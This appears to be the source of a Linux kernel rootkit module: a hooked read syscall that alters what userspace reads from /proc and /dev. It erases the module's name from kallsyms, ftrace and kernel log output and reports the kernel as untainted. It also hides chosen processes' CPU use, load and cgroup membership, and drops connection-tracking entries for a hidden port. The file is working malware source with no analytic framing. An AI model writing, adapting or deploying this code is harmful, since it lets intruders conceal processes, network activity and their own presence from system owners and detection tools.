#include <linux/module.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/dcache.h>
#include <linux/slab.h>
#include <linux/uaccess.h>
#include <linux/vmalloc.h>
#include <linux/pid.h>
#include <linux/string.h>

#include "sys_hooks.h"

asmlinkage long (*orig_read)(const struct pt_regs *regs);

static void filter_kallsyms(char *buf, long n)
{
	char tag[48];
	size_t tlen;
	char *p = buf;
	char *end = buf + n;

	snprintf(tag, sizeof(tag), "[%s]", THIS_MODULE->name);
	tlen = strlen(tag);

	while (p < end) {
		char *nl = memchr(p, '\n', end - p);
		char *lend = nl ? nl + 1 : end;
		size_t llen = (size_t)(lend - p);
		size_t j;
		int match = 0;

		for (j = 0; j + tlen <= llen; j++)
			if (!memcmp(p + j, tag, tlen)) {
				match = 1;
				break;
			}
		if (match)
			memset(p, ' ', nl ? (size_t)(nl - p) : llen);
		p = lend;
	}
}

static void filter_kmsg(char *buf, long n)
{
	const char *word = THIS_MODULE->name;
	size_t wlen = strlen(word);
	size_t i;

	for (i = 0; i + wlen <= (size_t)n; i++)
		if (!memcmp(buf + i, word, wlen))
			memset(buf + i, ' ', wlen);
}

enum proc_pid_file {
	PROC_FILE_NONE,
	PROC_FILE_STAT,
	PROC_FILE_SCHEDSTAT,
	PROC_FILE_TASK_STAT,
	PROC_FILE_LOADAVG,
};

static enum proc_pid_file path_proc_classify(const char *path, pid_t *out_pid)
{
	const char *p;
	pid_t pid;

	if (!strcmp(path, "/proc/loadavg")) {
		*out_pid = 0;
		return PROC_FILE_LOADAVG;
	}
	if (strncmp(path, "/proc/", 6) != 0)
		return PROC_FILE_NONE;
	p = path + 6;
	if (*p < '1' || *p > '9')
		return PROC_FILE_NONE;
	pid = parse_decimal_pid(&p);
	if (!strcmp(p, "/stat"))      { *out_pid = pid; return PROC_FILE_STAT; }
	if (!strcmp(p, "/schedstat")) { *out_pid = pid; return PROC_FILE_SCHEDSTAT; }
	if (!strncmp(p, "/task/", 6)) {
		p += 6;
		if (*p < '1' || *p > '9')
			return PROC_FILE_NONE;
		parse_decimal_pid(&p); 
		if (!strcmp(p, "/stat")) { *out_pid = pid; return PROC_FILE_TASK_STAT; }
	}
	return PROC_FILE_NONE;
}

static long zero_schedstat(char *buf, long n)
{
	static const char zeroed[] = "0 0 0\n";
	const long zlen = (long)(sizeof(zeroed) - 1);

	if (n <= 0)
		return n;
	memcpy(buf, zeroed, zlen < n ? zlen : n);
	if (zlen < n)
		memset(buf + zlen, ' ', n - zlen);
	return zlen < n ? zlen : n;
}

static void filter_loadavg(char *buf, long n)
{
	int sub = hidden_running_count();
	char *slash, *start, *q;
	char tmp[12];
	int cur, tlen, orig_len;

	if (!sub)
		return;
	slash = memchr(buf, '/', n);
	if (!slash || slash <= buf + 4)
		return;
	start = slash - 1;
	while (start > buf && *(start - 1) >= '0' && *(start - 1) <= '9')
		start--;
	cur = 0;
	for (q = start; q < slash; q++)
		cur = cur * 10 + (*q - '0');
	cur -= sub;
	if (cur < 0)
		cur = 0;
	orig_len = (int)(slash - start);
	tlen = snprintf(tmp, sizeof(tmp), "%d", cur);
	if (tlen <= orig_len) {
		int pad = orig_len - tlen;

		memset(start, ' ', pad);
		memcpy(start + pad, tmp, tlen);
	}
}

static void zero_stat_cpu(char *buf, long n)
{
	char *p, *end = buf + n;
	int i;

	for (p = end - 1; p >= buf; p--)
		if (*p == ')')
			break;
	if (p < buf)
		return;
	p++;

	for (i = 0; i < 11 && p < end; i++) {
		while (p < end && *p == ' ') p++;
		while (p < end && *p != ' ' && *p != '\n') p++;
	}
	for (i = 0; i < 2 && p < end; i++) {
		while (p < end && *p == ' ') p++;
		while (p < end && *p != ' ' && *p != '\n' && *p != '\0')
			*p++ = '0';
	}
}

static long filter_cgroup_procs(char *buf, long n)
{
	char *p = buf;
	char *end = buf + n;

	while (p < end) {
		char *nl = memchr(p, '\n', end - p);
		char *lend = nl ? nl + 1 : end;
		pid_t pid = 0;
		char *q = p;

		while (q < lend && *q >= '0' && *q <= '9')
			pid = pid * 10 + (*q++ - '0');
		if (pid > 0 && pid_is_hidden(pid)) {
			memmove(p, lend, (size_t)(end - lend));
			n -= (long)(lend - p);
			end -= (lend - p);
			continue;
		}
		p = lend;
	}
	return n;
}

static long filter_conntrack(char *buf, long n)
{
	char sport_tag[20], dport_tag[20];
	size_t slen, dlen;
	char *p = buf;
	char *end = buf + n;

	if (!hide_port)
		return n;

	snprintf(sport_tag, sizeof(sport_tag), "sport=%d ", hide_port);
	snprintf(dport_tag, sizeof(dport_tag), "dport=%d ", hide_port);
	slen = strlen(sport_tag);
	dlen = strlen(dport_tag);

	while (p < end) {
		char *nl = memchr(p, '\n', end - p);
		char *lend = nl ? nl + 1 : end;
		size_t llen = (size_t)(lend - p);
		bool drop = false;
		size_t i;

		for (i = 0; i + slen <= llen && !drop; i++)
			if (!memcmp(p + i, sport_tag, slen) ||
			    !memcmp(p + i, dport_tag, dlen))
				drop = true;
		if (drop) {
			memmove(p, lend, (size_t)(end - lend));
			n -= (long)(lend - p);
			end -= (lend - p);
			continue;
		}
		p = lend;
	}
	return n;
}

asmlinkage long hooked_read(const struct pt_regs *regs)
{
	int fd = (int)regs->di;
	char __user *ubuf = (char __user *)regs->si;
	long n;
	struct file *f;
	char pname[128];
	char *p;
	char *kbuf;
	pid_t proc_pid;
	enum proc_pid_file pfile;
	int is_sym, is_kmsg, is_proc, is_cgroup, is_conntrack;

	n = orig_read(regs);
	if (n <= 0)
		return n;
	f = fget(fd);
	if (!f)
		return n;
	p = d_path(&f->f_path, pname, sizeof(pname));
	fput(f);

	if (IS_ERR(p))
		return n;

	pfile = path_proc_classify(p, &proc_pid);
	is_sym = (strcmp(p, "/proc/kallsyms") == 0 ||
		strcmp(p, "/proc/vmallocinfo") == 0 ||
		strcmp(p, "/sys/kernel/debug/tracing/enabled_functions") == 0);
	is_kmsg = (strcmp(p, "/dev/kmsg") == 0 || strcmp(p, "/proc/kmsg") == 0);
	is_proc = (pfile == PROC_FILE_LOADAVG ||
		(pfile != PROC_FILE_NONE && proc_pid != 0 &&
		pid_is_hidden(proc_pid)));
	is_cgroup = (strstr(p, "/cgroup.procs") != NULL ||
		strstr(p, "/cgroup.threads") != NULL);
	is_conntrack = (strcmp(p, "/proc/net/nf_conntrack") == 0 ||
		strcmp(p, "/proc/net/ip_conntrack") == 0);

	if (!is_sym && !is_kmsg && !is_proc && !is_cgroup && !is_conntrack &&
	    strcmp(p, "/proc/sys/kernel/tainted") != 0)
		return n;

	kbuf = kvmalloc(n, GFP_KERNEL);
	if (!kbuf)
		return n;
	if (copy_from_user(kbuf, ubuf, n)) {
		kvfree(kbuf);
		return n;
	}
	if (strcmp(p, "/proc/sys/kernel/tainted") == 0) {
		memset(kbuf, 0, n);
		kbuf[0] = '0';
		kbuf[1] = '\n';
		n = 2;
	} else if (is_sym)
		filter_kallsyms(kbuf, n);
	else if (is_kmsg)
		filter_kmsg(kbuf, n);
	else if (pfile == PROC_FILE_SCHEDSTAT)
		n = zero_schedstat(kbuf, n);
	else if (pfile == PROC_FILE_LOADAVG)
		filter_loadavg(kbuf, n);
	else if (is_cgroup)
		n = filter_cgroup_procs(kbuf, n);
	else if (is_conntrack)
		n = filter_conntrack(kbuf, n);
	else
		zero_stat_cpu(kbuf, n);
	if (copy_to_user(ubuf, kbuf, n))
		n = -EFAULT;
	kvfree(kbuf);
	return n;
}
